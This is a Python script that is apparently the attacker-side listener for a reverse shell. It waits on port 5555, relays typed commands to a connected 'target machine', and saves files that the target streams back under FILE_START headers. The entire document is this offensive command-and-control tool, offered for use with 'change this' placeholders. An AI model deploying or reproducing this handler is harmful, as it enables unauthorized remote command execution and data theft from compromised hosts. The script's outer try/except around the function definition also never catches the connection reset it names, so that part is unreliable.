try:
    import sys
    import socket
    import os

    HOST = "0.0.0.0" # change this
    PORT = 5555 # change this

    def main():
        srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        srv.bind((HOST, PORT))
        srv.listen(1)
        print(f"[*] Listening on {HOST}:{PORT}...")

        conn, addr = srv.accept()
        print(f"[+] Connection from {addr}")
        conn.settimeout(0.1)

        buf = b""
        file_handle = None
        file_name = None
        file_remaining = 0
        at_prompt = False

        try:
            while True:
                try:
                    data = conn.recv(4096)
                    if not data:
                        print("\n[-] Connection closed.")
                        break
                    buf += data
                except socket.timeout:
                    pass

                while True:
                    if file_handle is not None:
                        if not buf:
                            break
                        take = min(len(buf), file_remaining)
                        file_handle.write(buf[:take])
                        buf = buf[take:]
                        file_remaining -= take
                        if file_remaining == 0:
                            file_handle.close()
                            print(f"\n[+] Saved file: {file_name}")
                            file_handle = None
                            file_name = None
                        continue

                    idx = buf.find(b"FILE_START ")
                    if idx != -1:
                        if idx > 0:
                            text = buf[:idx].decode("utf-8", errors="replace")
                            print(text, end="", flush=True)
                            if text.endswith("> "):
                                at_prompt = True
                        buf = buf[idx:]
                        nl = buf.find(b"\n")
                        if nl == -1:
                            break
                        line = buf[:nl].decode("utf-8", errors="replace").rstrip("\r")
                        buf = buf[nl + 1:]
                        _, fname, size_str = line.split(" ", 2)
                        file_name = os.path.basename(fname)
                        file_remaining = int(size_str)
                        file_handle = open(file_name, "wb")
                        print(f"[*] Receiving file {file_name} ({file_remaining} bytes)...")
                        at_prompt = False
                        continue

                    if buf:
                        text = buf.decode("utf-8", errors="replace")
                        print(text, end="", flush=True)
                        buf = b""
                        if text.endswith("> "):
                            at_prompt = True
                    break

                if at_prompt and file_handle is None:
                    at_prompt = False
                    try:
                        cmd = input()
                    except EOFError:
                        break
                    if cmd.strip().lower() == "exit":
                        conn.sendall((cmd + "\n").encode())
                        break
                    conn.sendall((cmd + "\n").encode())

        except KeyboardInterrupt:
            print("\n[*] Exiting.")
            
        finally:
            if file_handle:
                file_handle.close()
            conn.close()
            srv.close()

except ConnectionResetError:
    print("connection got reset by target machine. QUITING!")
    sys.exit(1)

if __name__ == "__main__":
    main()
